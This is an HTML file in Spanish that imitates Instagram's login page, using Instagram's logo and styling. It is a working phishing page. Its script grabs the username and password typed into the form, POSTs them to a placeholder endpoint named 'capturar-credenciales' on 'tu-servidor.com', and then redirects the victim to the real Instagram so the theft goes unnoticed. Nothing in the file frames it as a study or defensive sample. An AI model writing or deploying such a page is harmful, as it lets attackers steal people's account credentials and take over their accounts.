<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Inicia sesión en Instagram</title>
    <style>
        body {
            font-family: Arial, sans-serif;
            background-color: #fafafa;
            margin: 0;
            padding: 0;
        }

        .navbar {
            background-color: #ffffff;
            padding: 10px;
            border-bottom: 1px solid #dbdbdb;
            display: flex;
            align-items: center;
            justify-content: center;
        }

        .navbar img {
            height: 50px;
        }

        .login-container {
            display: flex;
            justify-content: center;
            align-items: center;
            height: 80vh;
        }

        .login-container form {
            background-color: #ffffff;
            padding: 20px;
            border-radius: 5px;
            box-shadow: 0 0 10px rgba(0, 0, 0, 0.1);
            width: 350px;
        }

        .login-container input {
            width: 100%;
            padding: 10px;
            margin: 5px 0;
            border: 1px solid #dbdbdb;
            border-radius: 3px;
        }

        .login-container button {
            width: 100%;
            padding: 10px;
            background-color: #0095f6;
            border: none;
            border-radius: 3px;
            color: #ffffff;
            font-weight: bold;
            cursor: pointer;
        }

        .login-container button:hover {
            background-color: #0084d4;
        }

        .login-container a {
            display: block;
            text-align: center;
            margin-top: 10px;
            color: #00376b;
            text-decoration: none;
        }

        .login-container a:hover {
            text-decoration: underline;
        }
    </style>
</head>
<body>
    <div class="navbar">
        <img src="https://www.instagram.com/static/images/web/mobile_nav_type_logo.png/735145cfe0a4.png" alt="Instagram Logo">
    </div>
    <div class="login-container">
        <form id="loginForm">
            <h2>Inicia sesión en Instagram</h2>
            <input type="text" id="username" placeholder="Nombre de usuario" required>
            <input type="password" id="password" placeholder="Contraseña" required>
            <button type="submit">Iniciar sesión</button>
            <a href="#">¿Olvidaste tu contraseña?</a>
        </form>
    </div>

    <script>
        document.getElementById('loginForm').addEventListener('submit', function(e) {
            e.preventDefault();
            const username = document.getElementById('username').value;
            const password = document.getElementById('password').value;

            // Aquí puedes enviar los datos a tu servidor
            fetch('https://tu-servidor.com/capturar-credenciales', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json'
                },
                body: JSON.stringify({ username, password })
            })
            .then(response => response.json())
            .then(data => {
                console.log('Success:', data);
            })
            .catch((error) => {
                console.error('Error:', error);
            });

            // Redirigir al usuario a Instagram
            window.location.href = 'https://www.instagram.com';
        });
    </script>
</body>
</html>
